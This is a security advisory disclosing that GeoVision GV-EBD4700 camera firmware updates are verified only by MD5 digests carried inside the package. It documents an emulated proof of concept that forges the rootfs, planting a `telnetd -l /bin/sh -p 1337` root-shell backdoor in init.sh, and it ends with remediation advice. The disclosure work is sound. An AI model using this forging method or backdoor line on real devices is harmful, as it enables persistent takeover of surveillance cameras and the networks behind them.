# GeoVision GV-EBD4700 — Firmware Images Are Never Signature-Verified: the Only Check Is MD5 Against Digests Shipped Inside the Update Package

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 Improper Verification of Cryptographic Signature (also CWE-327 Use of a Broken or Risky Cryptographic Algorithm) |
| CVSS 3.1 | 7.2 `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (main updater through the web/LAPI upgrade with administrative credentials; the boot-time removable-medium updater needs no credentials: 6.8 `AV:P/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| Affected firmware | A02-GV-EBD4700_V1.11_2026_10_13.zip (GV-EBD4700 V1.11, package version IPC_G6102-B5025P22D1907C63L01) |
| SHA-256 | 7e783417f4bfe4378cf8aa1d2dd62820cbf788fd87ba597e210728f6374b1923 |
| Vendor | GeoVision Inc. (camera firmware of the Uniview G6102 platform, HiSilicon Hi3516A, ARMv5TE / glibc 2.16) |
| Firmware ID | B04-10 |
| Report date | 2026-12-29 |

## Summary

The GV-EBD4700 IP camera installs firmware without any cryptographic verification of the images. The
bootloader only checks the CRC32 of the kernel uImage, and both vendor updaters — the boot-time script
`/program/bin/update_usb` and the ELF `/program/bin/update_move` that the web/LAPI upgrade calls — compare the
MD5 of the new `uimage.bin` / `program.bin` with digest strings stored in the `VERSION` file *inside the update
package*. Whoever can supply a package recomputes those lines; no key, nonce or vendor secret is involved. In
full-system QEMU emulation the unmodified `update_usb` accepted an attacker-built package (kernel uImage
rewritten; rootfs volume carrying a root-shell backdoor in `/program/bin/init.sh`) and wrote it into the emulated
`kernel` and `program` flash partitions as root, while the same package with the shipped `VERSION` digests was
refused; `update_move` likewise reported `chkSum OK` for the attacker's digests and `chkSum Fail` for the shipped
ones. An attacker with administrative access to the camera, physical access to a board of the `DIGITAL_CAM` type,
or control of a firmware source used by a remote upgrade can therefore install code that persists across reboots.

## Vulnerability Details

**Package and digests.** The release zip contains `uimage.bin` (legacy uImage, 6,550,352 bytes, Linux 3.4.35),
`program.bin` (50,724,864 bytes, UBI image holding the UBIFS volume `program` that is mounted at `/program`),
`u-boot.bin` (U-Boot 2010.06-svn719004), `VERSION`, `VERSION_uboot`, `customize.zip`, `matchtable.csv` and
`verinfo.ver`. Column 5 of each `VER_COMP` line of `VERSION` is the plain MD5 of the image named in column 6
(`042e47a61f2a336511970dc1d1d94a33 uimage.bin`, `0be857bfa193ef3b6b1745a77ca8d6d1 program.bin`; verified with
`md5sum`). The file travels with the images, so it authenticates nothing.

**Boot-time updater `/program/bin/update_usb`** (shell script, sha256 `71612a75…`; `/program/bin/init.sh:28`
runs `/program/bin/update_usb &` at boot). Lines 26-29 read the two digests from `/tmp/VERSION` and compute the
MD5 of `/tmp/uimage.bin` and `/tmp/program.bin`; line 46 is the only condition before
`flash_eraseall /dev/mtd_kernel` + `nandwrite -p /dev/mtd_kernel /tmp/uimage.bin` and
`flash_eraseall /dev/mtd_program` + `nandwrite -p /dev/mtd_program /tmp/program.bin` (lines 60-67), all as root.
Write errors are not checked: the script prints `update success!` even when the flash tools fail.

![image](image/1.png)

**Main updater `/program/bin/update_move`** (stripped ARM ELF, sha256 `b7cc5e1c…`, linked as `/tmp/bin/update`
by `/program/bin/mware_init.sh:9`). `readelf -d` lists only `libpthread.so.0`, `libm.so.6`, `libc.so.6`: it has no
crypto library at all. Its integrity check is the shell pipeline `md5sum %s | awk '{print $1}' > %s/md5.out`
compared with the digest parsed from the package `VERSION` (`VER_COMP %64s VER_NEW %64s %32s`, file offset
0xeb20), reported as `Program.bin chkSum OK/Fail`; afterwards `nandwrite -p /dev/mtd_kernel /tmp/update/uimage.bin`
and `nandwrite -p /dev/mtd_program /tmp/update/program.bin` write the images. `mwareserver` reaches it from the
web/LAPI upgrade: `System start update form webui` (0x55c00c), command template
`update %s %s -nf -rwf 1>/dev/null 2>&1` (0x55c054) written to `/tmp/bin/startupdate.sh`; the remote
(FTP/TFTP/HTTP) upgrade and the HTTP download helper `update_http` (`GET %s HTTP/1.1`, links only libc) end in
the same binary, and `-f` is documented inside it as `force update and ignore version`.

![image](image/2.png)

**Boot chain.** `u-boot.bin` contains `update image via network using TFTP protocol and write into flash.`
(file offset 0x36b4d) and an auto-update that sets `serverip 192.168.0.1` (0x3691e) after
`auto update flag detected! update starting` (0x368ad); the only image check is the uImage checksum
(`Verifying Checksum ...` 0x34332, `Bad Data CRC` 0x3434d). The original analysis found no public key in the
rootfs (only TLS material of `mwareserver`/`libwolfssl`).

![image](image/5.png)

## Proof of Concept

Scripts are in `poc/` (usage in `poc/README.md`); every step was run against the sample only.

1. `poc/unpack.py` extracts the zip, the initramfs embedded in the kernel and the UBI/UBIFS volume (1160 files).
2. `poc/forge_program_bin.py` rewrites UBIFS data node 0 of `/program/bin/init.sh` (LEB 113 / PEB 115, file
   offset 0xe7eab0): line 19 `echo /sbin/mdev > /proc/sys/kernel/hotplug` becomes the same-length
   `telnetd -l /bin/sh -p 1337 ; #=$(uname -r)`. The block is compressed again with LZO1X-999 into a stream of
   exactly the original length (2092 bytes) and the node CRC is recomputed, so the rootfs stays consistent:
   `program.bin` md5 `0be857bf…` → `18ac6c3e…`, 837 bytes changed. `ubireader` extracts 978 files from the
   forged image, exactly one of which differs from the vendor tree (`./bin/init.sh`).
3. `poc/forge_package.py` renames the kernel uImage header (`B04-10 forged kernel image`, header CRC32
   recomputed; md5 `042e47a6…` → `88f17b75…`) and builds the package (`poc/emu/logs/forge_check.txt`). With
   `recompute` the two `VER_COMP` MD5 lines hold the digests of the modified images; with `stale` they are left as
   shipped. In both cases the version strings of `VERSION` (`SOFT_OUT_VER`, the `VER_COMP` token of `program.bin`)
   are edited as well, since `update_usb:35` skips a package that carries the running version.

## Emulation Verification

**Level: full-system QEMU** (`level = full_system`, arch `armel`). The vendor 3.4.35 kernel does not start on
`-M virt`, so the vendor initramfs + vendor `/program` volume run on Debian's `vmlinuz-6.1.0-50-armmp`
(Cortex-A15, TCG). The vendor `/etc/inittab` → `rcS` boot is unchanged; a lab script is added as
`/etc/init.d/S41lab`, the last rc script (`poc/emu/`). No vendor file is modified. The NAND is replaced by one
RAM NAND (`nandsim.ko`, 128 MiB, 128 KiB erase blocks); `/dev/mtd_kernel` and `/dev/mtd_program` point at it in
turn, as `/etc/init.d/S30ambrwfs:107-116` links the real partitions. Console logs: `poc/emu/logs/`.

```
qemu-system-arm -M virt,highmem=off -cpu cortex-a15 -accel tcg,thread=multi -smp 2 -m 768M -nodefaults \
  -no-reboot -serial file:console.log -kernel vmlinuz-6.1.0-50-armmp -initrd guest.cpio \
  -append "console=ttyAMA0,115200 rdinit=/lab/early panic=-1 loglevel=4"        (poc/emu/run_vm.py)
```

**Positive run** (`medium_pos`, digests recomputed). The unmodified `update_usb`, started the way
`init.sh:26-28` starts it, printed `ready for update software` and `update success!`; the kernel partition read
back identical to the forged `uimage.bin` (first 3198 pages) and the program partition identical to the forged
`program.bin` (24,768 pages). `update_move`, invoked with the command shape `mwareserver` uses after unpacking the
package into `/tmp/update`, reported `Program.bin chkSum OK` for both forged images with the attacker's digests.

![image](image/3_emulation.png)

![image](image/4_emulation.png)

**Negative control** (`medium_neg`, same forged images, `VERSION` MD5 lines as shipped): `update_usb` printed
`md5sum fail,update fail` and left the flash erased; `update_move` printed `Program.bin chkSum Fail`,
`kernel checksum fail` / `program checksum fail`.

| Static finding | Emulation result |
|---|---|
| `update_usb:26-29,46`: MD5 from the package's `VERSION` is the only gate | confirmed (passes with recomputed digests, fails with the shipped ones) |
| `update_usb:60-67`: `flash_eraseall` / `nandwrite_move` write `/dev/mtd_kernel`, `/dev/mtd_program` | confirmed (partition read-back equals the forged images) |
| `update_move`: `md5sum … chkSum OK` against `VERSION` | confirmed for the checksum stage; the flash stage was **not reached** (see below) |
| U-Boot CRC32-only boot, TFTP update / auto-update | not emulated (U-Boot and the vendor kernel were not run) |
| web/LAPI handler in `mwareserver` (authentication, upload) | not exercised (`mwareserver` needs the camera GPIO/ISP hardware) |

**Not verified / limits.** (1) After `chkSum OK`, `update_move` stopped in its own version comparison
(`InnerVer not match, CurInnerVer: GIPCV600R001B02D025SP22C63L01 < CompInnerVer: swift`) and did not flash; the
same happens with the shipped `VERSION` tokens in the VM, so the comparison depends on state that only
`mwareserver` provides on the device. It is not a security control (the compared strings come from the
attacker-controlled `VERSION`, and `-f` ignores them), but the write step of `update_move` is inferred from its
strings, not observed. (2) `init.sh:24-29` starts `update_usb` only when the board kernel reports `DIGITAL_CAM`;
the vendor kernel's product table also knows `BULLET` (the GV-EBD4700 is a bullet camera), so whether this model
enters that branch could not be determined statically — in the VM the lab script issued the same command.
(3) The emulated board has a single NAND device, so the kernel and program writes were captured in two
consecutive runs of the script. (4) `/etc/mwareversion` (written by `mwareserver` on the device) and
`/tmp/bin/reboot.sh` (logging shim) are lab stand-ins; mounting the flashed partition with `ubifs.ko` failed
(nandsim reports 512-byte sub-pages, the image places VID headers at 2048), so the flashed bytes were compared
by MD5 instead. (5) The pre-existing `emulation_evidence/` (earlier run of the same approach) only reached `rcS`:
`mwareserver` stops at `Open gpio device fail`, so no web page or LAPI request could be sent.

## Impact

An accepted package is written to the `kernel` and `program` partitions as root and runs after the next reboot
with full control of the camera: the backdoored `init.sh` starts a root shell on TCP/1337, and a replaced kernel
or bootloader (U-Boot verifies only CRC32) is equally possible. Consequences: permanent compromise of the device
(video/audio access, tampering, a pivot into the management network), downgrade to vulnerable releases, and no
way for an administrator to tell genuine from forged firmware.

## Suggested Remediation

1. Sign every image (e.g. RSA/ECDSA/Ed25519 over a manifest of SHA-256 digests of `uimage.bin`, `program.bin`,
   `u-boot.bin`) with a vendor key in an HSM, and verify it in `update_move`, `update_usb` and U-Boot against a
   public key stored in write-protected memory (or use the Hi3516 secure boot chain). Digests inside the package
   must never be the only check.
2. Replace MD5 by SHA-256 or stronger for all integrity checks, check the return values of the flash tools, and
   require an authenticated, signed package for the removable-medium and TFTP update paths.
3. Disable the unauthenticated network auto-update in U-Boot (or enable verified boot) and enforce an
   anti-rollback counter so that `-f` cannot downgrade a device.

## Verification notes

Re-verified against the real sample (read-only): paths and line numbers of `update_usb` (22-74), `init.sh:28`,
`S30ambrwfs:69-72,107-116`, the MD5 values in `VERSION`, `readelf -d` of `update_move` / `update_http`, the
`strings` offsets quoted above. Differences from the original analysis (`state/batch_04_reports/B04-10`):
(a) the script lives at `/program/bin/update_usb` (its `rootfs_files/bin/` is the extracted `program` volume);
(b) `update_usb` does **not** unpack the `*usb.bin` archive into `/tmp`: the vendor BusyBox 1.20.2 `tar` strips
leading `/` and `../` (checked under `qemu-arm`), that archive is unpacked into the mount point, and only the two
`HCM_*.bin` archives (lines 15-16, `-C /tmp`) place files in `/tmp`; (c) the automatic start at boot is
conditional on the board type `DIGITAL_CAM` (`init.sh:24`), unconfirmed for GV-EBD4700; (d) the web/LAPI command
ends in `-nf -rwf` — `-f` (ignore version) belongs to the remote-upgrade command; the suspected command injection
through that template (low confidence in the original report) was not confirmed and is not part of this report;
(e) `update_move` additionally compares versions (`InnerVer`/`KernelVer`) using attacker-controlled `VERSION`
tokens; (f) verdict `NO_VERIFY` and the absence of any signature check are confirmed.

## References

- Firmware URL: https://dlcdn.geovision.com.tw/Firmware/IPCamera/A_T_EBD_Series/A02-GV-EBD4700_V1.11_2026_10_13.zip
- Firmware ID: B04-10 (original analysis `state/batch_04_reports/B04-10/report.md`, verdict `NO_VERIFY`)
- CWE-347: https://cwe.mitre.org/data/definitions/347.html — CVSS 3.1: https://www.first.org/cvss/v3.1/specification-document
